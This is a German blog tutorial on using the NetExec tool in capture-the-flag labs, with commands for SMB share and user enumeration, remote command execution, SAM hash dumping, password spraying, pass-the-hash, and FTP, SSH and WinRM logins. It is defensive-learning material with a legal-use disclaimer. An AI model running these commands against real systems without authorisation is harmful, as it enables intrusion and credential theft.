---
title: "NetExec 🕸️"
date: 2026-12-26T15:17:41+01:00
draft: false
hideLastModified: true
summaryImage: "img/netexec.jpg"
keepImageRatio: true
summary: "Ein Tool für viele Protokolle. Wie man NetExec in CTFs für SMB, FTP und mehr einsetzt."
showInMenu: false
tags: ["Hacking", "CTF", "Network"]
---

Ich bin über [NetExec](https://www.netexec.wiki/) zum ersten Mal in einem CTF gestolpert, und zwar bei einem simplen FTP-Server.
Dabei kann das Tool deutlich mehr, und ich kann mir gut vorstellen, es künftig öfter zu nutzen.
Deshalb hier ein kurzer Überblick.

NetExec (Kommando `nxc`) ist der aktiv gepflegte Nachfolger von CrackMapExec.
Die Idee: ein einziges Tool, um Netzwerkdienste über viele Protokolle hinweg zu **enumerieren** und mit Zugangsdaten zu **authentifizieren**.

{{< notificationBlue >}}
Disclaimer vorab: NetExec ist ein Werkzeug für legale Penetrationstests und CTFs. Nutzt es nur auf Systemen, die euch gehören oder für die ihr eine Erlaubnis habt.
{{< /notificationBlue >}}

## Grundaufbau 🧩

Jeder Aufruf folgt demselben Schema:

{{< codeWide language="bash" line-numbers="false" >}}
nxc <protokoll> <ziel> -u <user> -p <passwort> [optionen]
{{< /codeWide >}}

Als Protokoll unterstützt NetExec unter anderem `smb`, `ftp`, `ssh`, `winrm`, `ldap`, `mssql`, `rdp` und `nfs`.
Welche Optionen ein Protokoll kennt, zeigt zum Beispiel `nxc smb --help`.

## SMB: der Klassiker 🪟

In CTFs läuft am häufigsten SMB über Port 445. Schon ohne Zugangsdaten bekommt man nützliche Infos:

{{< codeWide language="bash" line-numbers="false" >}}
nxc smb 10.10.10.10
{{< /codeWide >}}

NetExec zeigt dann Hostname, Domäne, Betriebssystem und ob SMB-Signing erzwungen wird.

Oft erlaubt der Server anonyme Zugriffe (Null-Session oder Gast). Damit kann man schon die Freigaben auflisten:

{{< codeWide language="bash" line-numbers="false" >}}
# Null-Session
nxc smb 10.10.10.10 -u '' -p '' --shares

# Gast-Konto
nxc smb 10.10.10.10 -u guest -p '' --shares
{{< /codeWide >}}

Mit gültigen Zugangsdaten kann man deutlich mehr aufzählen:

{{< codeWide language="bash" line-numbers="false" >}}
nxc smb 10.10.10.10 -u bob -p 'Passwort1' --shares --users --groups
{{< /codeWide >}}

Ist der Benutzer lokaler Administrator, markiert NetExec das mit einem `(Pwn3d!)`. Dann kann man zum Beispiel Befehle ausführen oder Hashes dumpen:

{{< codeWide language="bash" line-numbers="false" >}}
# Befehl ausführen
nxc smb 10.10.10.10 -u admin -p 'Passwort1' -x whoami

# lokale Hashes aus der SAM ziehen
nxc smb 10.10.10.10 -u admin -p 'Passwort1' --sam
{{< /codeWide >}}

## Zugangsdaten prüfen 🔑

Hat man eine Liste von Benutzern und Passwörtern, probiert NetExec sie gegen den Dienst durch (Password Spraying):

{{< codeWide language="bash" line-numbers="false" >}}
nxc smb 10.10.10.10 -u users.txt -p passwords.txt --continue-on-success
{{< /codeWide >}}

- `--continue-on-success` macht weiter, auch wenn schon ein Treffer gefunden wurde.
- Erfolgreiche Logins werden grün (`[+]`) markiert, fehlgeschlagene rot (`[-]`).

Statt eines Passworts kann man auch einen NTLM-Hash übergeben (Pass-the-Hash):

{{< codeWide language="bash" line-numbers="false" >}}
nxc smb 10.10.10.10 -u admin -H <ntlm-hash>
{{< /codeWide >}}

## Andere Protokolle 🔌

Der große Vorteil ist, dass dasselbe Schema für viele Dienste funktioniert.
Mein Einstieg war, wie gesagt, FTP:

{{< codeWide language="bash" line-numbers="false" >}}
# FTP-Login prüfen und Inhalt auflisten
nxc ftp 10.10.10.10 -u anonymous -p '' --ls

# SSH-Zugangsdaten testen
nxc ssh 10.10.10.10 -u bob -p 'Passwort1'

# WinRM für eine Shell auf Windows
nxc winrm 10.10.10.10 -u admin -p 'Passwort1' -x whoami
{{< /codeWide >}}

Gerade für FTP und SSH ist das praktisch, um schnell gefundene Zugangsdaten gegen mehrere Hosts zu prüfen.

## Spickzettel 📝

| Befehl | Zweck |
| --- | --- |
| `nxc smb <IP>` | Host-Infos ohne Login |
| `nxc smb <IP> -u '' -p '' --shares` | Null-Session, Freigaben auflisten |
| `nxc smb <IP> -u u -p p --users` | Benutzer auflisten |
| `nxc smb <IP> -u u -p p -x whoami` | Befehl ausführen |
| `nxc smb <IP> -u u -p p --sam` | Lokale Hashes dumpen |
| `nxc smb <IP> -u u -H <hash>` | Pass-the-Hash |
| `nxc ftp <IP> -u u -p p --ls` | FTP-Login und Inhalt |

## Fazit

NetExec ist eins dieser Tools, bei denen man sich hinterher fragt, wie man vorher ohne ausgekommen ist.
Für die schnelle Enumeration und das Prüfen von Zugangsdaten über viele Protokolle hinweg ist es in CTFs Gold wert.
Alle Details stehen im sehr guten [offiziellen Wiki](https://www.netexec.wiki/). 🚩
